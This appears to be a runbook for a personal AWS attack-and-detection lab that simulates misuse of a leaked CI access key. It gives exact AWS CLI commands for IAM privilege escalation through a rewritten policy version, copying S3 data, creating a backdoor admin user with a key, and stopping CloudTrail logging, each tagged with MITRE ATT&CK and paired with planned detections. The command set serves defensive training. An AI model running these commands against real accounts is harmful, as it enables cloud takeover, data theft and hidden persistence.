# Scenario A: leaked access key

Story: a developer left the access key of a CI robot user (lab-dev-ci) in a file. An attacker found it. These are the exact commands the attacker runs, one step at a time.

## Rules

- Run only against my own lab account, from my own Mac.
- Every attacker command uses `--profile attacker`. That profile holds the lab-dev-ci key, taken straight from `terraform output`. The key is never written in this repo.
- Replace ACCOUNT-ID and BUCKET-NAME with the real values at run time. Never commit the real values.
- Run `date -u` before each step and write the UTC time in the notebook.

## Setup (once per run, in terraform/lab)

```
aws configure set aws_access_key_id "$(terraform output -raw lab_dev_ci_access_key_id)" --profile attacker
aws configure set aws_secret_access_key "$(terraform output -raw lab_dev_ci_secret_access_key)" --profile attacker
aws configure set region us-east-1 --profile attacker
```

## A1. Use the leaked key

MITRE ATT&CK: T1078.004 Valid Accounts: Cloud Accounts

```
aws sts get-caller-identity --profile attacker
```

Expected: works. Shows the account ID and the ARN of user lab-dev-ci.

## A2. Look at its own permissions

MITRE ATT&CK: T1069.003 Permission Groups Discovery: Cloud Groups

```
aws iam list-attached-user-policies --user-name lab-dev-ci --profile attacker
aws iam get-policy --policy-arn arn:aws:iam::ACCOUNT-ID:policy/lab-dev-ci-policy --profile attacker
aws iam get-policy-version --policy-arn arn:aws:iam::ACCOUNT-ID:policy/lab-dev-ci-policy --version-id v1 --profile attacker
```

Expected: the attacker sees iam:CreatePolicyVersion on its own policy. That is the way up.

## A3. Rewrite its own policy to full admin

MITRE ATT&CK: T1098.003 Account Manipulation: Additional Cloud Roles (privilege escalation)

```
aws iam create-policy-version --policy-arn arn:aws:iam::ACCOUNT-ID:policy/lab-dev-ci-policy --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' --set-as-default --profile attacker
```

Expected: new version v2, set as default. lab-dev-ci is now an admin. IAM changes can take a few seconds to apply everywhere, so wait about 15 seconds before A4.

## A4. List buckets and files

MITRE ATT&CK: T1619 Cloud Storage Object Discovery

```
aws s3 ls --profile attacker
aws s3 ls s3://BUCKET-NAME --recursive --profile attacker
```

Note: listing bucket names was allowed before A3. Listing the files inside the data bucket needs the admin rights from A3.

## A5. Copy the fake customer data

MITRE ATT&CK: T1530 Data from Cloud Storage

Run from the repo root (~/aws-attack-response-lab). The loot folder is in .gitignore and is deleted after every run.

```
aws s3 sync s3://BUCKET-NAME ./loot --profile attacker
```

Expected: downloads exports/fake_customers.csv (fake data only).

## A6. Create a backdoor admin user and key

MITRE ATT&CK: T1136.003 Create Account: Cloud Account, T1098.001 Additional Cloud Credentials

```
aws iam create-user --user-name lab-backdoor-admin --profile attacker
aws iam attach-user-policy --user-name lab-backdoor-admin --policy-arn arn:aws:iam::aws:policy/AdministratorAccess --profile attacker
aws iam create-access-key --user-name lab-backdoor-admin --query AccessKey.AccessKeyId --output text --profile attacker
```

The name starts with lab- so cleanup and the responder can find it. The last command prints only the new key ID, not the secret. A real attacker would keep the secret. This lab does not need it.

## A7. Turn off the cameras

MITRE ATT&CK: T1685.002 Disable or Modify Tools: Disable or Modify Cloud Log

```
aws cloudtrail stop-logging --name lab-trail --profile attacker
```

Expected: the trail stops recording. The StopLogging call itself is still recorded. Logging stays off until cleanup (attacks/cleanup.md).

## Planned detection (from the project plan)

| Step | Fast detection (EventBridge on CloudTrail) | GuardDuty |
|------|--------------------------------------------|-----------|
| A3 | CreatePolicyVersion by a lab- user | Maybe. New accounts may have no baseline. |
| A6 | CreateUser, CreateAccessKey, AttachUserPolicy by a lab- user | Maybe, same reason |
| A7 | StopLogging on lab-trail | Stealth:IAMUser/CloudTrailLoggingDisabled |
